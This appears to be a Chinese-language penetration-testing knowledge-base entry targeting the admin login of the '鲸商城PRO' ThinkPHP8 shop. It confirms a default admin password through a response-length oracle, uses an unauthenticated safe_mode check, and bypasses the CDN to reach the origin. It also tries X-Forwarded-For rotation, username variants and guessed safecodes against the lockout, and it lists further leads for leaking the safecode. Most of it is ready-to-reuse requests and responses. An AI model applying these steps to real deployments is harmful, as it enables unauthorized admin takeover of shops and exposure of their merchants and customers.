# 鲸商城PRO 后台 admin 默认口令 123456（72B/78B 分支判定）+ safe_mode oracle

## 结论
- 后台超管 `admin` 仍使用产品默认口令 `123456`；因开启二级密码，登录走「口令通过 → 再校验 safecode」两段式，响应体按段位分化，可用长度/文案直接判断口令正确性。
- `/index.php/adminApi/auth/checkSafeMode` 未鉴权返回 `safe_mode`，不消耗 24h 登录锁预算，可在被锁期间继续侦察（机制详见 kb 928，本条只做对照复现）。
- 未取得后台会话：safe_mode=1 的 safecode 是唯一剩余门槛，产品字典里没有默认值。

## 前置条件
- 目标为鲸商城PRO / 同类 ThinkPHP8 商城，后台 JSON API `/index.php/adminApi/` 可达（不带 `/index.php/` 前缀通常 404 + ~2308B ThinkPHP 页面）。
- 目标在 CDN 后：`curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>` 直连源站，否则会拿到代理页假 200。
- 无需 Cookie / Authorization / 验证码（登录口无图形码、无短信码）。

## 请求与响应（原文）

### A. 未授权 safe_mode oracle
```
POST /index.php/adminApi/auth/checkSafeMode HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"admin"}
```
```
HTTP 200 / 69B
{"code":200,"msg":"success","data":{"safe_mode":1}}
```
负控：
```
{"username":"zz_notexist_9911"}  ->  {"code":200,"msg":"success","data":{"safe_mode":0}}
```

### B. 口令正确性判定（不带 safecode）
```
POST /index.php/adminApi/auth/login HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"admin","password":"123456"}
```
```
HTTP 200 / 72B
{"code":500,"msg":"二级密码不正确","data":null}
```
对照（错误分支 / 不存在账号形态）：
```
HTTP 200 / 78B
{"code":500,"msg":"用户名或密码不正确","data":null}
```

### C. 带 safecode 仍是同一分支（逐发随机 XFF 不影响）
```
POST /index.php/adminApi/auth/login HTTP/1.1
Host: <HOST>
X-Forwarded-For: <RANDOM_PUBLIC_IP>
Content-Type: application/json

{"username":"admin","password":"123456","safecode":"<CANDIDATE>"}
```
```
HTTP 200 / 72B
{"code":500,"msg":"二级密码不正确"}
```
窗口内 5 个品牌派生 safecode 候选（域名/品牌缩写 + 年份/数字）全部 72B。

### D. 锁形态（本实例：账号粒度）
```
{"username":"admin","password":"123456","safecode":"123456"}   # 窗口内第 7 个登录请求
```
```
HTTP 200 / 92B
{"code":500,"msg":"错误次数太多，请24小时后重试"}
```
- 换 X-Forwarded-For（多个不同公网 IP）仍 92B；
- 用户名变体 `Admin` / `admin ` / ` admin` / `ADMIN` 仍 92B（服务端 trim + 大小写不敏感归一化）。

## 判据表
| 响应 | 长度 | 含义 |
|---|---|---|
| `二级密码不正确` | ~72B | **用户名 + 口令均正确**，仅被 safecode 拦截 ⇒ 弱口令成立 |
| `用户名或密码不正确` | ~78B | 账号不存在或口令错（两者不可分） |
| `错误次数太多，请24小时后重试` | ~92B | 已锁，本窗口内不能再判 |
| 200 + token | — | safe_mode=0 且登录成功，直接接管 |

## 操作系统层的结论边界
- 能证明：默认口令 `123456` 有效（72B 分支只在口令校验通过后出现）。
- 不能证明：已登录后台。safecode 是独立保护码，需另找泄露面（后台前端 bundle/config、插件未授权读、数据库/配置读取、同账号在其它入口复用），拿登录口令字典刷 safecode 无意义。
- `/install/` 返回「你已经安装过该系统」（install.lock 在位）⇒ 不能走安装向导重建管理员口令。

## 关联
- kb 928：`/index.php/adminApi/auth/checkSafeMode` 免鉴权 safe_mode oracle（含大小写/空白归一化矩阵、与锁解耦的证明）。
- kb 822：商户端 `/merchantApi/user/login` 同类三态 oracle（该端命中态为 70B「二级密码不正确」，与后台 72B 同理不同接口）。
- kb 600：登录锁按 X-Forwarded-For 计数 → XFF 轮换爆破。**注意：该打法不是所有实例成立**，本条目标为账号粒度锁，XFF 轮换与大小写变体均无效（见 D 段）。